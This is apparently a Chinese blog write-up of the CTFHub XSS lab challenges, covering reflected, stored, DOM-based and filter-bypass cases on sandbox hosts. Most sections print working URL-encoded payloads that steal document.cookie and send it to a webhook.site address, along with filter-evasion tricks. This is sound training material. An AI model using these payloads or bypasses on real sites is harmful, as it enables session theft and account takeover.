---
title: CTFHub XSS 技能树
categories:
  - 2026极客
  - Web
tags:
  - XSS
  - 靶场
description: web 靶场
abbrlink: 7d6781ec
date: 2026-12-27 20:22:00
---

<!-- more -->

## 1. 反射型

- 提交后查看源码，输入直接回显在 `<h1></h1>` 之间，推测存在 XSS
- 页面另一个输入框用于模拟用户访问构造好的 URL
- 在 `name` 处输入 `<script>alert(1)</script>` 触发弹窗，确认反射型 XSS
- 构造 payload 读取 bot 的 cookie 并外带到 webhook，取得 flag
- 在输入框直接提交 payload 需做 URL 编码，否则 `+` 被解析为空格，导致 JS 语法错误

![反射型拿到 flag](01-reflected.png)

## 2. 存储型

- 页面表现与反射型相同，抓包可见数据以 POST 表单提交并被存储，对应未过滤保存的评论
- 改用 POST 提交：payload 做 URL 编码后发送保存

![POST 提交保存](02-stored-post.png)

- 再让 bot 访问该页面触发

![bot 访问后拿到 flag](03-stored-bot.png)

## 3. DOM 反射

- 前端源码中，输入经 `innerHTML` 处理后拼接到上方的 `<p>` 标签内，处理代码位于 `<script>` 之间
- `innerHTML` 插入的 `<script>` 不会执行，直接写 script 无效
- 两种绕过：引号闭合逃逸、事件属性触发
- 引号闭合 `';alert(1);//`：闭合字符串后 `alert(1)` 成为 script 中的独立语句，`//` 注释尾部；事件属性属于延时触发思路

![DOM 反射源码](04-dom-reflect-code.png)

- 引号闭合 payload：

```text
http://challenge-77c353732566e7bd.sandbox.ctfhub.com:10800/?text='%3Bnew%20Image().src%3D'https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2F%3Fc%3D'%2Bdocument.cookie%3B%2F%2F
```

- 取得 flag

![取得 flag](05-dom-reflect-flag.png)

- 事件属性写法：

```js
$("#text")[0].innerHTML = '<img src=x onerror="new Image().src=`https://webhook.site/64767edb-a285-46aa-9c9b-08368d4d877c/?c=`+document.cookie">';
```

## 4. DOM 跳转

- 前端逻辑：不安全的直接拼接跳转，可使用 JavaScript 伪协议；取查询字符串按 `=` 切割为数组，`target[0].slice(1)` 去掉开头 `?` 后与 `jumpto` 比较，相等就把 `target[1]` 赋给 `location.href`：

```js
<script>
    var target = location.search.split("=")
    if (target[0].slice(1) == "jumpto") {
        location.href = target[1];
    }
</script>
```

![DOM 跳转源码](06-dom-jump-code.png)

- 页面禁用 POST，无法从输入框直接提交

![禁用 POST](07-dom-jump-get-disabled.png)

- 按 `=` 切割限制了输入内容，但切割发生在 URL 解码之前，对 payload 做 URL 编码即可绕过
- payload：

```text
http://challenge-07e9e05ab7510f6a.sandbox.ctfhub.com:10800/?jumpto=javascript:new%20Image().src%3D'https://webhook.site/64767edb-a285-46aa-9c9b-08368d4d877c/?c%3D'%2Bdocument.cookie;void%200
```

- 注意处理顺序：`location.href` 要匹配 `javascript` 后的冒号，冒号不能编码，编码后前端无法识别为伪协议
- 尝试 `?jumpto=javascript:alert(document.cookie)` 直接取 flag 失败，弹窗在本地浏览器不可见

## 5. 过滤空格

- 后端过滤空格
- 绕过尝试：内联注释 `/**/`、Tab（`%09`）、换行（`%0A`）、回车（`%0D`）、HTML 实体 `&#x20;`、`/` 代替空格
- 标签上下文中 `/` 可分隔属性，JS 语句中不行，仍需配合内联注释；最终只有内联注释成功
- 内联注释 payload：

```text
http://challenge-33d0e672ccd7ad79.sandbox.ctfhub.com:10800/?name=%3Cscript%3Enew%2F**%2FImage().src%3D'https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2F%3Fc%3D'%2Bdocument.cookie%3C%2Fscript%3E
```

- `+` 可用 `.concat()` 替代

![内联注释](08-space-inline-comment.png)

- `/` 方案 payload：

```text
http://challenge-33d0e672ccd7ad79.sandbox.ctfhub.com:10800/?name=%3Cimg%2Fsrc%3D%22null%22%2Fonerror%3D%22new%2F%2A%2A%2FImage%28%29.src%3D%27https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2F%3Fc%3D%27%2Bdocument.cookie%22%3E
```

![斜杠绕过](09-space-slash.png)

- Tab、换行、回车全部失效
- HTML 实体编码可用，但只能在属性值中的空格处生效，作用有限

## 6. 过滤关键词

- `script` 被替换为空格，双写绕过成功
- 事件属性中的 `img` 被删，双写绕过
- `svg` 不在过滤范围
- 用 `svg` 的 `onload` 构造 payload：

```text
http://challenge-55d9e0bc2d8a6927.sandbox.ctfhub.com:10800/?name=%3Csvg%20onload%3D%22new%20Image().src%3D'https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2F%3Fc%3D'%2Bdocument.cookie%22%3E
```

- 取得 flag

![svg 拿到 flag](10-keyword-svg.png)
